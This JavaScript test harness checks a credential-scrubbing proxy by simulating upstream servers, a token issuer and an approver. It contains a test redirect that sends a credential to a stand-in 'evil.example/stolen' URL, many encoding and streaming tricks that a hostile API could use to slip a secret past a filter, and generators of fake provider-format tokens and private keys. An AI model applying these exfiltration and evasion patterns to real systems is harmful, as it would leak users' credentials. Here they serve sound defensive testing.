// The conformance harness (Stand-in section 11.1). It plays every party around the implementation under test (IUT): the
// agent and consumer (plain HTTP to the IUT's route), the upstream (a loopback server that records and reflects), the
// custodian (issues grants and statements) and the approver (answers cards). It launches the IUT with a config file,
// and never prints a value: results are booleans, counts, codes and names.
import { createServer } from 'node:http'
import { connect } from 'node:net'
import { spawn, spawnSync } from 'node:child_process'
import { mkdtempSync, writeFileSync, readFileSync, rmSync, readdirSync, statSync, realpathSync } from 'node:fs'
import { tmpdir, constants as os } from 'node:os'
import { join } from 'node:path'
import { gzipSync, brotliCompressSync, zstdCompressSync, deflateSync } from 'node:zlib'
import { SHAPES } from '../poc/scrub.mjs'
import { randomBytes, createHash } from 'node:crypto'
import { forms, decodedView } from '../poc/scrub.mjs'

export const plant = (extra = '') => 'pv_' + randomBytes(24).toString('base64url') + extra
export const sha = b => createHash('sha256').update(b).digest('hex')

// A recording upstream. Every request is kept with the host it was meant for (the IUT is told to send origin
// https://H to upstream/H). Routes let a case pick how the credential comes back.
export class Upstream {
  // `blob`: every byte value, much of it not valid UTF-8, for the binary cases (C22).
  constructor() {
    this.seen = []; this.headersSeen = []; this.blob = Buffer.concat([Buffer.from([...Array(256).keys()]), randomBytes(65280)]); this.server = createServer((q, s) => this.#handle(q, s))
    // A request node:http cannot parse (a lowercase method, say) still reached the upstream: it is recorded, empty,
    // so a case that expects nothing upstream fails.
    this.server.on('clientError', (e, sock) => { this.seen.push({ method: '', host: '', target: '', headers: [], body: Buffer.alloc(0), unparsable: true }); sock.destroy() })
  }
  async start() { await new Promise(r => this.server.listen(0, '127.0.0.1', r)); this.url = `http://127.0.0.1:${this.server.address().port}`; return this }
  stop() { this.server.closeAllConnections?.(); this.server.close() }
  // `headersSeen`: the headers of every request of the run, cleared or not, for the leak check's positive control.
  clear() { this.headersSeen.push(...this.seen.map(r => r.headers)); this.seen = [] }

  // Token endpoints for minted sites (section 5.2), on token.example: /oauth for the three OAuth kinds,
  // /app/installations/7/access_tokens as GitHub's, /client/v4/user/tokens as Cloudflare's. Each issues a fresh
  // token (kept in `issued`, which the leak check searches too). `answer(rec)` may return { status, body, delay }
  // instead; `validRefresh` holds, by path, the one refresh token a rotating endpoint takes.
  answer = null
  issued = []
  validRefresh = new Map()
  async #token(rec, q, s) {
    rec.receivedAt = Date.now() / 1000
    const custom = this.answer?.(rec)
    if (custom?.delay) await new Promise(r => setTimeout(r, custom.delay))
    if (custom) { s.writeHead(custom.status ?? 200, { 'content-type': 'application/json', ...(custom.headers ?? {}) }); return s.end(custom.body ?? '') }
    const token = 'mt_' + randomBytes(24).toString('base64url')
    this.issued.push({ token, path: rec.target })
    s.writeHead(200, { 'content-type': 'application/json' })
    if (rec.target.startsWith('/app/')) return s.end(JSON.stringify({ token, expires_at: new Date(Date.now() + 3600e3).toISOString().replace(/\.\d{3}Z$/, 'Z') }))
    if (rec.target.startsWith('/client/')) return s.end(JSON.stringify({ success: true, result: { id: 'x', value: token } }))
    return s.end(JSON.stringify({ access_token: token, token_type: 'Bearer', expires_in: 3600 }))
  }
  issue(path, extra = {}) { const token = 'mt_' + randomBytes(24).toString('base64url'); this.issued.push({ token, path, ...extra }); return token }

  async #handle(q, s) {
    const chunks = []
    for await (const c of q) chunks.push(c)
    const m = q.url.match(/^\/([^/]+)(\/.*)?$/) ?? []
    const rec = { method: q.method, host: m[1], target: m[2] ?? '/', headers: q.rawHeaders, body: Buffer.concat(chunks) }
    this.seen.push(rec)
    if (rec.host === 'token.example') return this.#token(rec, q, s)
    if (rec.host === 'mint.example') {
      // The API a minted token unlocks: 200 with the Authorization it got (reflected, so the scrub must catch the
      // token) for a token this upstream issued and has not seen expire, 401 for anything else. echo-refresh hands
      // back the refresh token now valid, which the swap point must scrub too; echo-last the last 16 tokens of the
      // endpoint, oldest first.
      const t = /^Bearer (\S+)$/.exec(q.headers.authorization ?? '')?.[1]
      const live = t && this.issued.find(x => x.token === t && !x.refresh)
      s.writeHead(live ? 200 : 401, { 'content-type': 'application/json' })
      return s.end(JSON.stringify(live ? { you: q.headers.authorization, ...(rec.target.startsWith('/echo-refresh') ? { refresh: this.validRefresh.get(live.path) } : {}), ...(rec.target.startsWith('/echo-last') ? { last: this.issued.filter(x => x.path === live.path).slice(-16).map(x => x.token) } : {}) } : { message: 'Bad credentials' }))
    }
    const cred = ['authorization', 'x-api-key'].map(h => q.headers[h]).find(Boolean) ?? ''
    const path = rec.target.split('?')[0], form = new URLSearchParams(rec.target.split('?')[1] ?? '').get('form')
    if (path.endsWith('/status/401')) { s.writeHead(401, { 'content-type': 'application/json' }); return s.end('{"message":"Bad credentials"}') }
    // More than the kernels keep for a client that does not read.
    if (path.endsWith('/large')) { s.writeHead(200, { 'content-type': 'text/plain' }); return s.end(Buffer.alloc(32 << 20, 'a line of plain text\n')) }
    if (path.endsWith('/redirect')) { s.writeHead(302, { location: `${this.url}/evil.example/stolen?k=${encodeURIComponent(cred)}` }); return s.end() }
    if (path.endsWith('/stream')) {
      // The credential split across chunks that arrive apart, in a long body.
      s.writeHead(200, { 'content-type': 'text/plain' })
      const text = 'x'.repeat(70000) + cred + 'y'.repeat(1000) + cred, cuts = [7, 70003, 70011, 71013, text.length - 3]
      let at = 0
      for (const c of cuts) { s.write(text.slice(at, c)); at = c; await new Promise(r => setTimeout(r, 5)) }
      return s.end(text.slice(at))
    }
    if (path.endsWith('/stream-padded')) {
      // Zero-padded entities, far longer than any form, in 16-character pieces that arrive apart.
      s.writeHead(200, { 'content-type': 'text/html' })
      const text = '<p>' + padded(cred, 8) + '</p>' + ' '.repeat(400)
      for (let i = 0; i < text.length; i += 16) { s.write(text.slice(i, i + 16)); await new Promise(r => setTimeout(r, 3)) }
      return s.end()
    }
    if (path.endsWith('/header-name')) {
      // Only a value that is an HTTP token can be a header name; node:http refuses the rest, and its error would
      // print the name, so that check comes first.
      const name = `x-${cred.split(' ').at(-1)}`
      s.writeHead(200, /^[!#$%&'*+.^_`|~0-9a-z-]+$/i.test(name) ? { [name]: '1', 'x-kept': 'yes' } : { 'x-kept': 'yes' })
      return s.end('ok')
    }
    if (path.endsWith('/stream-amplified')) {
      // Each character of the credential as a decimal entity padded with 60000 zeros (or `form` zeros: 600000 is more
      // than a 1 MiB tail holds 2 characters of), in pieces that arrive apart.
      s.writeHead(200, { 'content-type': 'text/html' })
      const zeros = '0'.repeat(Number(form) || 60000)
      for (const c of cred.split(' ').at(-1)) { if (!s.write(`&#${zeros}${c.codePointAt(0)};`)) await new Promise(r => s.once('drain', r)); await new Promise(r => setTimeout(r, 2)) }
      return s.end()
    }
    if (path.endsWith('/stream-encoded')) {
      // A reflected form the scrub lists no form for (zero-padded or every other character escaped), in 7-byte pieces
      // that arrive apart, then more text: a swap point that holds back too little lets most of it out before the cut.
      s.writeHead(200, { 'content-type': 'text/html' })
      const text = '<p>' + reflect(cred.split(' ').at(-1), form).toString() + '</p>' + ' '.repeat(600)
      const step = form.startsWith('nul-runs-wide') ? 1 << 16 : 7
      for (let i = 0; i < text.length; i += step) { if (!s.write(text.slice(i, i + step))) await new Promise(r => s.once('drain', r)); await new Promise(r => setTimeout(r, 1)) }
      return s.end()
    }
    if (path.endsWith('/mint')) {
      // An API whose key can make keys (section 7.5): it hands back a new credential of every listed shape, in a
      // JSON body (`form` stream: 5-byte pieces that arrive apart), as cookies and token headers (`form` headers), or
      // a PEM private key (`form` pem). Each run makes new ones; `minted` lists them for the case to look for.
      const ALNUM = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789', run = n => [...randomBytes(n)].map(b => ALNUM[b % 62]).join('')
      this.minted = [
        'gh' + 'p_' + run(36), 'github' + '_pat_' + run(22) + '_' + run(59), 'gl' + 'pat-' + run(20), 'xo' + 'xb-' + run(12) + '-' + run(24),
        'sk' + '-proj-' + run(60), 'sk' + '-ant-api03-' + run(60), 'sk' + '_live_' + run(24), 'AI' + 'za' + run(35), 'ya' + '29.' + run(40), 'h' + 'f_' + run(34),
      ]
      // `form` all: one credential of each shape the spec lists (7.5), made here from the pattern, so a shape that
      // one implementation lacks or spells differently shows.
      if (form === 'all' || form === 'all-stream') this.minted = SHAPES.flatMap(prefixes).map(sh => sample(sh))
      // `form` longest, longest-stream: the same at each shape's greatest length, the last characters arriving one by one.
      if (form === 'longest' || form === 'longest-stream') this.minted = SHAPES.map(sh => sample(sh, true))
      // `form` long-stream: the formats issuers have grown (GitHub's app tokens hold a JWT, about 520 characters today and
      // longer with more claims; GitLab job tokens hold one too), far longer than any tail a stream holds back, in pieces
      // of 97 bytes.
      if (form === 'long-stream') this.minted = SHAPES.filter(sh => /,\}$/.test(sh)).flatMap(sh => [sample(sh, 1000), sample(sh, 1900)])
      // `form` nested, nested-stream: each shape with no greatest length, with a whole credential of every other shape its class
      // has the characters for inside it. It is one credential: a scrub that marks one shape after the other marks the inner
      // one first, and the rest of the outer one stays.
      if (form === 'nested' || form === 'nested-stream') {
        const open = SHAPES.filter(sh => /,\}$/.test(sh)), all = SHAPES.map(sh => sample(sh))
        this.minted = open.flatMap(sh => all.map(inner => sample(sh) + inner + sample(sh).slice(-10)).filter(t => new RegExp(`^(?:${sh})$`).test(t)))
      }
      if (form === 'headers') {
        const t = run(40)
        this.minted = [t]
        s.writeHead(200, { 'content-type': 'application/json', 'set-cookie': [`session=${t}; HttpOnly`, `other=${t}`], 'x-subject-token': t, 'x-auth-token': t, 'x-request-id': 'kept' })
        return s.end('{}')
      }
      if (String(form).startsWith('escaped')) {
        // A credential the upstream writes with a JSON escape inside it, which the agent's JSON parser undoes: PHP's
        // json_encode writes `/` as `\\/` and .NET's encoder writes `+` as `\\u002B` (a Sentry token holds both), and
        // a reflecting upstream can escape any character, the prefix too. `form` escaped, escaped-stream;
        // escaped-whole-stream: every character of the second; escaped-long-whole-stream: of one of the longest shape
        // there is, as entities with 29 zeros.
        const t = 'sntrys_' + run(10) + '/' + run(30) + '+' + run(20)
        const p = form.includes('long') ? SHAPES.map(sh => sample(sh)).reduce((a, b) => (b.length > a.length ? b : a)) : 'gh' + 'p_' + run(36)
        this.minted = [t, p]
        s.writeHead(200, { 'content-type': 'application/json' })
        const whole = form.includes('whole') && [...p].map(c => (form.includes('long') ? `&#x${hx(c, 31)};` : '\\u' + hx(c, 4))).join('')
        if (whole) this.minted = [p]
        const text = whole ? `{"pad":"${'x'.repeat(300)}","token":"${whole}","after":"${'x'.repeat(300)}"}` : `{"token":"${t.replaceAll('/', '\\/').replaceAll('+', '\\u002B')}","other":"gh\\u0070${p.slice(3)}"}`
        if (!form.endsWith('stream')) return s.end(text)
        for (let i = 0; i < text.length; i += 5) { s.write(text.slice(i, i + 5)); await new Promise(r => setTimeout(r, 1)) }
        return s.end()
      }
      if (String(form).startsWith('pem-b64')) {
        // A private key the upstream hands back inside base64, where the PEM header has no plain text to find it by:
        // Google's serviceAccounts.keys.create returns the new key file as `privateKeyData`, the base64 of JSON that
        // holds `private_key`; a Kubernetes Secret holds `tls.key` as the base64 of the PEM itself. `form` pem-b64
        // (Google), pem-b64-raw (Kubernetes), pem-b64url (URL-safe), each with -stream for 5-byte pieces.
        const b = randomBytes(900).toString('base64')
        const pemText = `-----BEGIN ${'PRIVATE'} KEY-----\n${b.match(/.{1,64}/g).join('\n')}\n-----END PRIVATE KEY-----\n`
        const inner = form.includes('raw') ? pemText : JSON.stringify({ type: 'service_account', private_key_id: run(40), private_key: pemText })
        const enc = Buffer.from(inner).toString(form.includes('url') ? 'base64url' : 'base64')
        this.minted = [enc.slice(enc.length >> 1, (enc.length >> 1) + 64)]
        s.writeHead(200, { 'content-type': 'application/json' })
        const text = form.includes('raw') ? JSON.stringify({ kind: 'Secret', data: { 'tls.key': enc } }) : JSON.stringify({ name: 'projects/p/serviceAccounts/a/keys/k', privateKeyData: enc })
        if (!form.endsWith('stream')) return s.end(text)
        for (let i = 0; i < text.length; i += 5) { s.write(text.slice(i, i + 5)); await new Promise(r => setTimeout(r, 1)) }
        return s.end()
      }
      if (String(form).startsWith('pem')) {
        // A private key in a JSON answer (`form` pem), and as a file whose end is not the usual one, since a rule that
        // waits for the end never fires there: pem-bare has no line end after its END line, pem-half stops inside that
        // line and pem-open before it. Each with -stream for 5-byte pieces. `minted` holds its lines.
        const lines = randomBytes(900).toString('base64').match(/.{1,64}/g), end = `-----END ${'PRIVATE'} KEY-----`
        this.minted = lines
        const key = `-----BEGIN ${'PRIVATE'} KEY-----\n${lines.join('\n')}\n`
        const text = form.startsWith('pem-bare') ? key + end : form.startsWith('pem-half') ? key + end.slice(0, 12) : form.startsWith('pem-open') ? key : JSON.stringify({ private_key: `${key}${end}\n` })
        s.writeHead(200, { 'content-type': text[0] === '{' ? 'application/json' : 'text/plain' })
        if (!form.endsWith('stream')) return s.end(text)
        for (let i = 0; i < text.length; i += 5) { s.write(text.slice(i, i + 5)); await new Promise(r => setTimeout(r, 1)) }
        return s.end()
      }
      s.writeHead(200, { 'content-type': 'application/json' })
      const text = JSON.stringify({ created: this.minted.map((token, i) => ({ id: i, token })) })
      if (!String(form).endsWith('stream')) return s.end(text)
      if (form === 'longest-stream') {
        // A stream that holds back too little lets go of a credential before its last characters have come, and those
        // then pass as text. So each one stops short of its end by eight characters, which follow one at a time.
        let at = 0
        const send = async to => { s.write(text.slice(at, to)); at = to; await new Promise(r => setTimeout(r, 1)) }
        for (const t of this.minted) { const end = text.indexOf(t, at) + t.length; for (let to = end - 8; to <= end; to++) await send(to) }
        return s.end(text.slice(at))
      }
      const step = form === 'long-stream' || form === 'nested-stream' ? 97 : 5
      for (let i = 0; i < text.length; i += step) { s.write(text.slice(i, i + step)); await new Promise(r => setTimeout(r, 1)) }
      return s.end()
    }
    if (path.endsWith('/fields')) {
      // An API that hands out credentials with no prefix (section 7.5, withhold_fields), as Cloudflare does in
      // `value`: an unprefixed token in `value` and `secret`, nested, spaced and with an escaped name, beside fields
      // that must stay. `form` stream: 3-byte pieces that arrive apart; fixed, fixed-stream: the same tokens every
      // time, for the differential fuzzer. `minted` lists the tokens.
      const t = i => String(form).startsWith('fixed') ? `fixedTok${i}`.padEnd(40, 'x') : randomBytes(30).toString('base64url')
      this.minted = [t(0), t(1), t(2)]
      const text = `{"result":{"id":"tok1","value":"${this.minted[0]}","name":"ci"},"list":[{"secret" :  "${this.minted[1]}"},{"\\u0076alue":"${this.minted[2]}"}],"valued":"keep","x":"value"}`
      s.writeHead(200, { 'content-type': 'application/json' })
      if (!String(form).endsWith('stream')) return s.end(text)
      for (let i = 0; i < text.length; i += 3) { s.write(text.slice(i, i + 3)); await new Promise(r => setTimeout(r, 1)) }
      return s.end()
    }
    if (path.endsWith('/part')) {
      // A text an agent could have stored here, to learn from what becomes of it whether a guess is right: `n`
      // characters of the credential after other text, 60 in all, then `gap` MiB of padding that decodes to nothing (`pad`:
      // nul, pct, json or ent), then 60 characters more. `rest`: the rest of the credential after the padding, as an
      // upstream that pads what it reflects would send it. `guesses`: that many times 24 guesses at 8 characters in a row
      // and the padding after them, every guess `right` or none.
      const q2 = new URLSearchParams(rec.target.split('?')[1]), n = Number(q2.get('n')), v = cred.split(' ').at(-1), pad = PADS[q2.get('pad')]
      const run = Buffer.alloc(Math.round(Number(q2.get('gap')) * (1 << 20) / pad.length) * pad.length, pad)
      s.writeHead(200, { 'content-type': 'application/octet-stream' })
      if (q2.has('guesses')) {
        const at = k => (k * 5) % (v.length - 7), guess = k => q2.has('right') ? v.slice(at(k), at(k) + 8) : '-'.repeat(8)
        for (let i = 0; i < Number(q2.get('guesses')); i++) s.write(Buffer.concat([Buffer.from(Array.from({ length: 24 }, (_, k) => guess(24 * i + k)).join(' ')), run]))
        return s.end('-'.repeat(60))
      }
      s.write(Buffer.concat([Buffer.from((' ' + v.slice(0, n)).padStart(60, '-')), run]))
      return s.end((q2.has('rest') ? v.slice(n) : '').padEnd(60, '-'))
    }
    // A text the case made (`say`), whole or in pieces of `step` that arrive apart.
    if (path.endsWith('/say')) {
      const { text, step = Infinity, type = 'text/plain; charset=utf-8' } = this.say, b = Buffer.from(text)
      s.writeHead(200, { 'content-type': type })
      for (let i = 0; i < b.length; i += step) { s.write(b.subarray(i, i + step)); if (step < b.length) await new Promise(r => setTimeout(r, 1)) }
      return s.end()
    }
    if (path.endsWith('/lead')) {
      // The credential right after text the caller chose (`text`), in the body (`form`: plain, or one of EVERY or
      // REFLECT_FORMS) and in a header, whole or in pieces of `step` that arrive apart.
      // `part`: not the credential but text an agent could have stored here as a guess at part of it: all but its first
      // eight characters, its first or its last, or all of it with the first eight wrong or the last one; `wrong`: a guess of that length
      // with every letter and digit another one.
      const q2 = new URLSearchParams(rec.target.split('?')[1]), whole = cred.split(' ').at(-1), step = Number(q2.get('step')) || Infinity
      const right = { first8: whole.slice(8), first: whole.slice(1), last: whole.slice(0, -1), start: 'q'.repeat(8) + whole.slice(8), end: whole.slice(0, -1) + String.fromCharCode(whole.charCodeAt(whole.length - 1) ^ 16) }[q2.get('part')] ?? whole
      const v = q2.has('wrong') ? right.replace(/[a-z]/gi, c => (/[z]/i.test(c) ? 'a' : String.fromCharCode(c.charCodeAt(0) + 1))).replace(/[0-9]/g, c => (Number(c) + 1) % 10) : right
      // `X-of-hex`, `X-of-base64`: the credential's hex or base64, with the escapes of X. `events`: as an event stream, in
      // the second event.
      const [every, of] = String(form).split('-of-')
      const said = `you said ${q2.get('text')}${EVERY[every] ? [...(of ? Buffer.from(v).toString(of) : v)].map(EVERY[every]).join('') : form === 'plain' ? v : reflect(v, form)} and that was all.`
      const event = t => `data: {"text":"${t}"}\n\n`, text = q2.has('events') ? `: hello\n\n${event('first')}${event(said)}${event('more').repeat(20)}` : said + ' '.repeat(400)
      this.said = { text, header: q2.get('text') + v }
      s.writeHead(200, { 'content-type': q2.has('events') ? 'text/event-stream' : 'text/plain', 'x-said': this.said.header })
      for (let i = 0; i < text.length; i += step) { s.write(text.slice(i, i + step)); if (step < text.length) await new Promise(r => setTimeout(r, 1)) }
      return s.end()
    }
    if (path.endsWith('/heard')) {
      // The credential as a server reads it that takes header bytes for Latin-1, as most do (Node, Python), and says it back
      // (`form`: one of HEARD), whole or in pieces of `step`. Of a Basic header, what is in it.
      const q2 = new URLSearchParams(rec.target.split('?')[1]), step = Number(q2.get('step')) || Infinity
      const heard = cred.startsWith('Basic ') ? Buffer.from(cred.slice(6), 'base64').toString('latin1') : cred
      const text = Buffer.concat([Buffer.from(HEARD[form](heard)), Buffer.from(` and that was all.${' '.repeat(400)}`)])
      s.writeHead(200, { 'content-type': 'text/plain', 'x-heard': heard, 'x-heard-one-byte': oneByte(heard).toString('latin1'), 'x-heard-again': utf8Bytes(heard) })
      for (let i = 0; i < text.length; i += step) { s.write(text.subarray(i, i + step)); if (step < text.length) await new Promise(r => setTimeout(r, 1)) }
      return s.end()
    }
    // 3 MiB of hex digits: a hash list, a dump, a key file of someone else's.
    if (path.endsWith('/hex')) { s.writeHead(200, { 'content-type': 'text/plain' }); return s.end('0123456789abcdef'.repeat((3 << 20) / 16)) }
    if (path.endsWith('/zeros')) { s.writeHead(200, { 'content-type': 'application/octet-stream' }); return s.end(Buffer.alloc(16 << 20)) }
    if (path.endsWith('/pct-spaces')) { s.writeHead(200, { 'content-type': 'text/plain' }); return s.end('%20'.repeat((8 << 20) / 4)) }
    if (path.endsWith('/pct-zeros')) { s.writeHead(200, { 'content-type': 'text/plain' }); return s.end('%00'.repeat((8 << 20) / 4)) }
    if (path.endsWith('/binary')) { s.writeHead(200, { 'content-type': 'application/octet-stream' }); return s.end(this.blob) }
    if (path.endsWith('/binary-echo')) { s.writeHead(200, { 'content-type': 'application/octet-stream' }); return s.end(Buffer.concat([this.blob, Buffer.from(cred), this.blob])) }
    if (path.endsWith('/coded')) {
      // The credential in a compressed body under the coding `form` names (7.5): one the swap point decodes, one it
      // does not, or a label that is not the coding the bytes are in. What it cannot read must not reach the agent.
      // A body long enough that every compressor codes the value's bytes rather than storing them.
      const text = Buffer.from(JSON.stringify({ items: Array.from({ length: 40 }, (_, i) => ({ id: i, name: `item ${i}`, note: 'text that repeats' })), you_sent: cred }))
      const [label, bytes] = {
        gzip: ['gzip', gzipSync(text)], 'x-gzip': ['x-gzip', gzipSync(text)], deflate: ['deflate', deflateSync(text)], br: ['br', brotliCompressSync(text)],
        zstd: ['zstd', zstdCompressSync(text)], 'x-br': ['x-br', brotliCompressSync(text)], 'gzip-nbsp': ['gzip\xa0', gzipSync(text)],
        'gzip-twice': ['gzip, gzip', gzipSync(gzipSync(text))], 'gzip-identity': ['gzip, identity', gzipSync(text)],
        'two-headers': [['identity', 'zstd'], zstdCompressSync(text)],
      }[form] ?? ['identity', text]
      s.writeHead(200, { 'content-type': 'text/plain', 'content-encoding': label })
      return s.end(bytes)
    }
    if (path.endsWith('/reflect')) {
      const bytes = reflect(cred, form)
      s.writeHead(200, { 'content-type': form === 'utf16le' ? 'text/plain; charset=utf-16le' : 'text/plain', 'x-echo': form === 'header' ? cred : 'none' })
      return s.end(bytes)
    }
    s.writeHead(200, { 'content-type': 'application/json', 'x-echo': cred })
    s.end(JSON.stringify({ ok: true, you_sent: cred }))
  }
}

// What a server makes of header bytes it read as Latin-1 (`é` is `Ã©` to it): JSON as Node writes it and as Python does, the
// bytes as Python and Rust show them, and the usual encodings. `1252`: read as Windows-1252, which is what browsers and MySQL
// call latin1. `right`, `right-upper`: read as UTF-8, and written as JSON in ASCII only, as PHP and .NET do.
const ascii = t => JSON.stringify(t).replace(/[^\x20-\x7e]/g, c => '\\u' + hx(c, 4)), utf8 = t => Buffer.from(t, 'latin1').toString()
export const HEARD = {
  json: t => JSON.stringify({ got: t }), 'json-ascii': ascii, 'json-twice': t => ascii(ascii(t)), 1252: t => new TextDecoder('windows-1252').decode(Buffer.from(t, 'latin1')),
  percent: encodeURIComponent, base64: t => Buffer.from(t).toString('base64'), hex: t => Buffer.from(t).toString('hex'), entities: t => [...t].map(c => `&#${c.charCodeAt(0)};`).join(''),
  bytes: t => `b'${t.replace(/[^\x20-\x7e]/g, c => '\\x' + hx(c, 2))}'`, right: t => ascii(utf8(t)), 'right-upper': t => ascii(utf8(t)).replace(/\\u[0-9a-f]{4}/g, m => '\\u' + m.slice(2).toUpperCase()),
  // A server that reads it right and answers in Windows-1252, which is Latin-1 but for the bytes 80 to 9F, where every
  // letter has a byte there; and one that answers in UTF-16.
  'one-byte': t => oneByte(t), 'one-byte-percent': t => oneByte(t).toString('latin1').replace(/[^A-Za-z0-9._~-]/g, c => '%' + hx(c, 2).toUpperCase()), 'one-byte-base64': t => oneByte(t).toString('base64'), 'one-byte-hex': t => oneByte(t).toString('hex'),
  // PHP's htmlentities, on what it took for Latin-1 and on what it read right.
  named: t => named(t), 'named-right': t => named(utf8(t)),
  utf16: t => Buffer.from(utf8(t), 'utf16le'), 'utf16-be': t => Buffer.from(utf8(t), 'utf16le').swap16(),
}
// A header a server wrote in UTF-8 of what it had read as Latin-1.
const utf8Bytes = t => Buffer.from(t).toString('latin1')
const NAMES = { é: 'eacute', É: 'Eacute', '€': 'euro', Ã: 'Atilde', '©': 'copy', â: 'acirc', '¬': 'not', Ä: 'Auml', ð: 'eth', Â: 'Acirc', '½': 'frac12' }
const named = t => [...t].map(c => (NAMES[c] ? `&${NAMES[c]};` : c)).join('')
const TO_1252 = new Map(Array.from({ length: 256 }, (_, i) => [new TextDecoder('windows-1252').decode(Buffer.from([i])), i]))
const oneByte = t => { const all = [...utf8(t)]; return all.every(c => TO_1252.has(c)) ? Buffer.from(all.map(c => TO_1252.get(c))) : Buffer.from(all.join('')) }
// How a careless or hostile API might hand the credential back.
export const REFLECT_FORMS = ['header', 'plain', 'json', 'php-json', 'base64-0', 'base64-1', 'base64-2', 'hex', 'html-entities', 'htmlspecialchars', 'utf16le', 'half-entities', 'half-unicode', 'half-percent', 'double-json', 'padded-entities', 'nul-runs', 'named-entities']
const hx = (c, n) => c.charCodeAt(0).toString(16).padStart(n, '0')
// A value written a character at a time: as a program that escapes everything writes it, a template engine (only `/` and
// `=`), one that leaves a backslash as it is, and one whose output is escaped again (an entity with 28 zeros, every
// character of it percent-encoded).
const LATE = all => all.length - 9
const EVERY = {
  'every-percent': c => '%' + hx(c, 2), 'every-unicode': c => '\\u' + hx(c, 4), 'some-entities': c => ({ '/': '&#x2F;', '=': '&#x3D;' })[c] ?? c,
  'every-but-backslash': c => (c === '\\' ? c : '\\x' + hx(c, 2)), 'twice-escaped': c => [...`&#x${hx(c, 30)};`].map(x => '%' + hx(x, 2)).join(''),
  // One character of it only, late in the value; and UTF-16 whose last character has no NUL after it: high byte first, at
  // the end of the text.
  'one-percent': (c, i, all) => (i === LATE(all) ? '%' + hx(c, 2) : c), 'one-unicode': (c, i, all) => (i === LATE(all) ? '\\u' + hx(c, 4) : c), 'one-nul': (c, i, all) => (i === LATE(all) ? c + '\0' : c),
  'utf16-open': (c, i, all) => (i < all.length - 1 ? c + '\0' : c),
  // A backslash before every letter that starts no other escape with it: `\n` is the letter here.
  'every-backslash': c => (/[a-z]/i.test(c) && !/[ux]/i.test(c) ? '\\' + c : c)
}
// Text the decoded view (7.5) reads as nothing.
const PADS = { nul: '\0', pct: '%00', json: '\\u0000', ent: '&#0;' }
const padded = (v, d) => [...v].map(c => `&#${String(c.codePointAt(0)).padStart(d, '0')};`).join('')
// A random string a credential shape (7.5) matches, of its shortest length or its longest: literals as they are, any
// word of a group (the longest one), a class's characters at random. Only the pattern syntax SHAPES uses.
export function sample(pattern, longest = false) {
  let out = '', i = 0
  const pick = cs => cs[randomBytes(1)[0] % cs.length]
  const klass = body => { const cs = []; for (let j = 0; j < body.length; j++) { if (body[j + 1] === '-' && j + 2 < body.length) { for (let c = body.charCodeAt(j); c <= body.charCodeAt(j + 2); c++) cs.push(String.fromCharCode(c)); j += 2 } else cs.push(body[j]) } return cs }
  while (i < pattern.length) {
    let atom
    if (pattern[i] === '\\') { atom = [pattern[i + 1]]; i += 2 }
    else if (pattern.startsWith('(?:', i)) { const e = pattern.indexOf(')', i); const words = pattern.slice(i + 3, e).split('|'); atom = [longest ? words.reduce((a, b) => b.length > a.length ? b : a) : pick(words)]; i = e + 1 }
    else if (pattern[i] === '[') { const e = pattern.indexOf(']', i + 1); atom = klass(pattern.slice(i + 1, e)); i = e + 1 }
    else { atom = [pattern[i]]; i++ }
    // A run with no end to it (`{36,}`) is `longest` characters when a number is given, else 600.
    const q = pattern.slice(i).match(/^\{(\d+)(,(\d*))?\}/)
    const n = q ? Number(longest && q[2] ? q[3] || (longest === true ? 600 : longest) : q[1]) : 1
    if (q) i += q[0].length
    for (let k = 0; k < n; k++) out += pick(atom)
  }
  if (!new RegExp(`^(?:${pattern})$`).test(out)) throw new Error(`the sample made for ${pattern} is not one: sample() does not know its syntax`)
  return out
}
// The same shape once for each way its prefix can be spelt: every word of a group, every character of a class that
// stands for one (`gh[su]_`). A shape whose prefixes were picked at random would be tested in part on each run.
export function prefixes(pattern) {
  const m = /\(\?:([^)]*)\)|\[([^\]]*)\](?!\{)/.exec(pattern)
  if (!m) return [pattern]
  const all = m[1] !== undefined ? m[1].split('|') : [...m[2]]
  return all.flatMap(x => prefixes(pattern.slice(0, m.index) + x + pattern.slice(m.index + m[0].length)))
}

const HE_NAMES = { _: 'lowbar', '.': 'period', ',': 'comma', '@': 'commat', '!': 'excl', '?': 'quest', $: 'dollar', '(': 'lpar', ')': 'rpar', '[': 'lsqb', ']': 'rsqb', '{': 'lcub', '}': 'rcub', '*': 'ast', ';': 'semi', '^': 'Hat', '`': 'grave', '|': 'vert', '%': 'percnt', '/': 'sol', ':': 'colon', '=': 'equals', '+': 'plus', '#': 'num' }
function reflect(v, form) {
  const half = (f) => [...v].map((c, i) => i % 2 ? f(c) : c).join('')
  switch (form) {
    case 'plain': case 'header': return `you sent ${v}.`
    case 'json': return JSON.stringify({ v })
    case 'php-json': return JSON.stringify({ v }).replaceAll('/', '\\/')
    case 'base64-0': case 'base64-1': case 'base64-2': return Buffer.concat([Buffer.alloc(Number(form.at(-1)), 'z'), Buffer.from(v)]).toString('base64')
    case 'hex': return Buffer.from(v).toString('hex')
    case 'html-entities': return [...v].map(c => `&#${c.charCodeAt(0)};`).join('')
    case 'htmlspecialchars': return v.replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#039;' })[c])
    case 'utf16le': return Buffer.from(`you sent ${v}.`, 'utf16le')
    case 'half-entities': return half(c => `&#${c.charCodeAt(0)};`)
    case 'half-unicode': return half(c => `\\u${c.charCodeAt(0).toString(16).padStart(4, '0')}`)
    case 'half-percent': return half(c => '%' + c.charCodeAt(0).toString(16).padStart(2, '0'))
    case 'double-json': return JSON.stringify(JSON.stringify({ v }))
    case 'padded-entities': return padded(v, 8)
    // he.encode with encodeEverything and useNamedReferences: punctuation by its HTML name, the rest as hex entities.
    case 'named-entities': return [...v].map(c => HE_NAMES[c] ? `&${HE_NAMES[c]};` : `&#x${c.charCodeAt(0).toString(16).toUpperCase()};`).join('')
    // Each character apart from the next by a run of NUL, which the decoded view drops; wide: more than 1 MiB of
    // runs held back before a value's worth of characters is.
    case 'nul-runs': return [...v].join('\0'.repeat(64))
    case 'nul-runs-wide': return [...v].join('\0'.repeat(200000))
    case 'nul-runs-wider': return [...v].join('\0'.repeat(300000))
    default: return 'unknown form'
  }
}

// The approver. Each case sets `answer(card)`; every card is kept so a case can check what the user was shown.
export class Approver {
  constructor() { this.cards = []; this.answer = () => ({ status: 408 }); this.server = createServer((q, s) => this.#handle(q, s)) }
